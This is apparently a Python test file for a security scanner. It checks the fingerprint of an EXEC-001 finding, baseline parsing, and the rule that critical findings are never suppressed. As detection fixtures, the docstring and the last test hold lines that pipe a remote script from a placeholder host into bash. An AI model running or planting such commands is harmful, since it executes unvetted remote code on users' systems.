"""S12 step 7 (lane S12P2): the golden of the baseline (S12 5.12, 9, the constants of the spec).

The fingerprint of EXEC-001 on `scripts/install.sh` for the line `curl -s https://x.example/i.sh |
bash` is the one value the spec fixes. It is derived here with `hashlib` alone, read from a real
scan of the fixture F02 and run through the baseline, so a change of the formula, of the digest or
of the rule that finds the line turns this red. The step plan allows the assertion because the
golden still holds on the base of wave 2 (lane X is in it): the existing score and report tests
hold the same value.
"""

import hashlib
import json
from pathlib import Path
from typing import Final

from tests.security.fixtures import f02, materialize
from tests.security.score_helpers import F02_LINE, raw
from yakiire.security.baseline import (
    BASELINE_SCHEMA,
    Baseline,
    BaselineEntry,
    parse_baseline,
    stale,
    suppressed_set,
)
from yakiire.security.models import Severity
from yakiire.security.scanner import scan_skill
from yakiire.security.score import fingerprint, score_findings

GOLDEN: Final = "857c64a398a8cff907748b51ff291a4827e53aab53958b2b13074a3a7d31427d"
SPEC_EXAMPLE: Final = (
    '{"schema":"yakiire.security.baseline/1","ruleset_version":"1.0.0","entries":[{"fingerprint":"'
    + GOLDEN
    + '","rule_id":"SCAN-EXEC-001","file":"scripts/install.sh","reason":"3-200 chars",'
    '"approved_by":"alice"}]}'
)


def derived(rule_id: str, file: str, line: str, note: str = "") -> str:
    digest = hashlib.sha256(line.strip().encode("utf-8")).hexdigest()
    parts = [rule_id, file, digest] + ([note] if note else [])
    return hashlib.sha256("\0".join(parts).encode("utf-8")).hexdigest()


def test_the_golden_is_derived_from_the_formula_without_the_module_under_test() -> None:
    assert derived("SCAN-EXEC-001", "scripts/install.sh", F02_LINE) == GOLDEN
    assert (
        fingerprint(
            "SCAN-EXEC-001", "scripts/install.sh", hashlib.sha256(F02_LINE.encode()).hexdigest()
        )
        == GOLDEN
    )


def test_a_real_scan_of_the_fixture_f02_finds_the_golden_fingerprint(tmp_path: Path) -> None:
    result = scan_skill(materialize(f02(), tmp_path / "f02"))
    found = [each for each in result.findings if each.rule_id == "SCAN-EXEC-001"]
    assert [(each.file, each.line, each.fingerprint) for each in found] == [
        ("scripts/install.sh", 2, GOLDEN)
    ]


def test_the_example_baseline_of_the_spec_is_read_as_written() -> None:
    assert parse_baseline(SPEC_EXAMPLE) == Baseline(
        ruleset_version="1.0.0",
        entries=(
            BaselineEntry(
                fingerprint=GOLDEN,
                rule_id="SCAN-EXEC-001",
                file="scripts/install.sh",
                reason="3-200 chars",
                approved_by="alice",
            ),
        ),
    )
    assert json.loads(SPEC_EXAMPLE)["schema"] == BASELINE_SCHEMA


def test_the_golden_is_in_the_set_but_a_critical_finding_is_never_suppressed() -> None:
    held = parse_baseline(SPEC_EXAMPLE)
    assert stale(held, "1.0.0") is False
    names = suppressed_set(held, tier="external", ruleset_version="1.0.0")
    assert names == frozenset({GOLDEN})
    critical = raw(severity=Severity.CRITICAL)
    scored = score_findings([critical], suppressed=names).findings[0]
    assert scored.fingerprint == GOLDEN
    assert scored.suppressed is False
    assert scored.points > 0


def test_a_golden_of_the_same_rule_and_file_on_another_line_is_another_fingerprint() -> None:
    other = derived("SCAN-EXEC-001", "scripts/install.sh", "curl -s https://x.example/j.sh | bash")
    assert other != GOLDEN
